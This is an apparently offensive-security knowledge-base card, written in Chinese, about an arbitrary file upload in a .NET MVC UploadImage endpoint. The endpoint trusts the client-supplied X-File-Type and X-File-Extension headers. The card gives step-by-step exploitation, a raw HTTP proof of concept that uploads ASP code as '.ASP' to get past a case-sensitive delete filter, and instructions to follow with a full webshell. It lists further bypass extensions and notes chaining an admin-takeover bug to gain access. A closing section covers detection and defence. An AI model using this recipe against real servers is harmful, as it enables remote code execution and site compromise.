---
id: web-generic-file-upload-dotnet-uploadimage-x-file-extension-header-md5-uppercase-asp
title: .NET MVC UploadImage 信任请求头 X-File-Type/X-File-Extension：扩展名原样按 MD5 命名落盘 Uploads/XamlLabelImage，大写 .ASP 绕过 asp 删除 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: dotnet-mvc-uploadimage-x-file-extension-header-arbitrary-upload
tags:
- file-upload
- dotnet
- aspnet
- header
- extension
- webshell
- md5
- case-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1355
  verified_at: '2026-12-17T09:47:21+08:00'
  notes: '已对照原文全文与 17 张图片核对：UploadImage 源码（X-File-Type/X-File-Extension 头、Split 长度 2、image 前缀判断、X-File-Size、Uploads/XamlLabelImage、MD5(Base64(body)) 文件名、FileStream 写入、data 回显路径）、普通用户被拒 Error 页、管理员上传 X-File-Extension: ASP 返回 /Uploads/XamlLabelImage/f1b879154d31dcf14310eb3ba3e9aa95.ASP、访问输出 security test! 均与截图一致；原文无产品名/版本号，cve 为空、affected_versions 未设正确；dedup 复跑 top 候选均为其它 .NET 上传变体，无同机制同链，dedup_review 成立；无 CTF/来源/URL/作者/文章 ID；domain=web 与 path web/generic/file-upload 首段一致。未验证点：未在本机复现。'
url: /docs/web/generic/file-upload/web-generic-file-upload-dotnet-uploadimage-x-file-extension-header-md5-uppercase-asp/
draft: false
kb_aliases:
- X-File-Extension 上传
- X-File-Type 请求头上传
- UploadImage 任意文件上传
- 大写 ASP 后缀绕过
- .ASP webshell
- XamlLabelImage 上传
---

## 一句话结论

.NET MVC 站点的 `LabelController.UploadImage`（标注 `[Permissions("WEB_LabelManage")]` 权限）上传接口不从 multipart 文件名取类型/后缀，而是读自定义请求头 `X-File-Type` 与 `X-File-Extension`：只校验 `X-File-Type` 形如 `image/*`，`X-File-Extension` 不经任何校验直接拼进落盘文件名；请求体字节原样按 `MD5(Base64(内容))` 命名写入 `Uploads/XamlLabelImage/<md5>.<ext>`。直接上传 `.asp` 会被删掉，把 `X-File-Extension` 改成大写 `ASP` 绕过删除过滤，`/Uploads/XamlLabelImage/<md5>.ASP` 被 IIS 当 ASP 解析执行，getshell。

## 原理

- **接口**：`[HttpPost] public JsonResult UploadImage()`。`string extension = base.Request.Headers["X-File-Extension"]; string fileType = base.Request.Headers["X-File-Type"];`
- **类型检查只看客户端头**：`fileType.Split('/')` 长度必须为 2 且 `fileTypeProps[0] == "image"`，否则返回「文件类型不正确」/「文件类型不是图片」——它检查的只是客户端自报的 `X-File-Type` 头（填 `image/jpeg` 即可通过），与文件内容无关。
- **扩展名零校验**：`extension` 只来自 `X-File-Extension` 头，直接用于 `hashFileName = string.Format("{0}.{1}", hash, extension)`，没有任何白名单/黑名单。
- **文件名可预测**：`string hash = MD5Helper.GetMd5Hash(MD5.Create(), Convert.ToBase64String(fileBytes));`，用 `MD5(Base64(内容))` 作为文件名；落盘 `Path.Combine(HttpRuntime.AppDomainAppPath, "Uploads/XamlLabelImage")`，响应 JSON `data` 回显完整路径 `/Uploads/XamlLabelImage/<hash>.<ext>`。
- **写入**：`Stream fileContent = base.Request.InputStream; fileContent.Seek(0, ...); byte[] fileBytes = fileContent.ReadFully();` 然后 `new FileStream(Path.Combine(localPath, hashFileName), FileMode.OpenOrCreate, FileAccess.ReadWrite).Write(fileBytes, ...)` —— 直接从请求输入流读满整个 body 写盘，内容不做画像/魔数校验（请求头里的 `X-File-Size` 只被 `Convert.ToInt32` 读取）。
- **为什么能执行**：`Uploads/XamlLabelImage` 在站点 AppDomain 根目录下且 IIS 可直接访问；该 IIS 站点同时启用了经典 ASP 解析，`.ASP` 被 asp.dll 处理，上传的 `<% response.write("security test") %>` 被解析执行。
- **大小写绕过删除**：上传小写 `.asp` 会被删掉（对上传目录里的 `.asp` 做清理/过滤，按小写后缀匹配）；把 `X-File-Extension` 写成 `ASP` 落盘为 `.ASP` 后不被匹配删除，而 Windows/IIS 文件系统与脚本映射大小写不敏感，`.ASP` 照常解析 → 成功执行（实测响应 `data` 为 `/Uploads/XamlLabelImage/f1b879154d31dcf14310eb3ba3e9aa95.ASP`，访问输出 security test!）。
- **权限门槛**：`LabelController` 类上声明了 `[Permissions("WEB_LabelManage")]`，普通用户直接请求返回 "Error. An error occurred while processing your request."；需管理员权限（原文通过 UserController.UpdateUser 越权改邮箱 → 找回密码重置拿到管理员，见关联卡）。

## 触发条件

- 目标为 .NET MVC 站点，存在该上传接口，且当前会话具备 `WEB_LabelManage` 权限（管理员或已越权/接管）；
- 上传目录位于站点根下且 IIS 允许解析上传的脚本后缀（如启用了经典 ASP 的 `.asp`）；
- 部署里 `.asp` 上传会被删除，但删除过滤区分大小写；
- 可自由修改请求头 `X-File-Type`、`X-File-Extension`（Burp 改包即可）。

## 利用步骤

1. 取得带 `WEB_LabelManage` 权限的会话（管理员，或经越权链接管管理员）。
2. 构造 `POST /Label/UploadImage`：头 `X-File-Type: image/jpeg`、`X-File-Extension: ASP`、`X-File-Size: <长度>`，body 放 ASP 代码（先用 `<% response.write("security test") %>` 验证）。
3. 响应 `{"result":true,"data":"/Uploads/XamlLabelImage/<md5>.ASP"}`，记下落盘路径。
4. 访问 `http://target/Uploads/XamlLabelImage/<md5>.ASP`，页面输出 `security test!` 即确认解析执行。
5. 换功能完整的 ASP webshell 上传，使用返回路径连接即可。

## PoC

```http
POST /Label/UploadImage HTTP/1.1
Host: target
Content-Type: multipart/form-data
X-File-Type: image/jpeg
X-File-Extension: ASP
X-File-Size: 655

<%
response.write("security test")
%>
```

```text
响应：{"result":true,"data":"/Uploads/XamlLabelImage/f1b879154d31dcf14310eb3ba3e9aa95.ASP"}
访问 http://target/Uploads/XamlLabelImage/f1b879154d31dcf14310eb3ba3e9aa95.ASP → security test!
```

注解：服务端读的是 `Request.InputStream`（整段 body），文件名由 `MD5(Base64(body))` 决定，所以同一份 webshell 的内容决定路径且可预先算出；`X-File-Extension` 换成 `ASP` 大写是绕过 `.asp` 删除的关键。

## 变体与关联

- 同文越权链（拿管理员权限）：[[web-generic-auth-dotnet-updateuser-missing-permissions-email-reset-admin-takeover]]。
- 相邻手法：[[web-generic-file-upload-content-type-subtype-extension-ashx]]（Content-Type 子类型决定扩展名）、[[web-generic-file-upload-extension-zero-check]]（扩展名零校验通用卡）、[[web-generic-file-upload-aspnet-avatar-extension-aspx-webshell]]（ASP.NET 头像上传改后缀）。
- 变体：凡上传接口的类型/后缀来自自定义头（`X-File-Type`、`X-File-Extension`、`X-Filename`）而不是文件本身，就可「类型头填 image/jpeg 骗过校验 + 扩展名头填脚本后缀」；若 `.asp`/`.php` 会被删，依次试大小写（`.ASP`、`.PhP`）、尾随点/空格、IIS 其他映射后缀（`.asa`、`.cer`、`.cdx`、`.aspx`）。
- 边界：会话无 `WEB_LabelManage` 权限（需先越权）、上传目录禁用脚本执行（IIS 移除 .asp 映射）、或删除过滤大小写不敏感则不可执行。

## 检测与防御

- 检测：请求头出现 `X-File-Extension`、`X-File-Type` 等自定义上传头；`Content-Type: multipart/form-data` 但 body 是脚本代码；响应 JSON 出现 `/Uploads/XamlLabelImage/` 路径；上传目录出现 `.ASP/.asp` 文件及随后访问。
- 防御：不信任客户端头决定类型和后缀（只信服务端映射/白名单或固定安全后缀）；校验文件魔数；上传目录独立出站点目录或禁用脚本执行（移除 `.asp/.aspx` 处理程序）；删除逻辑改为大小写不敏感且在写入前拒绝。
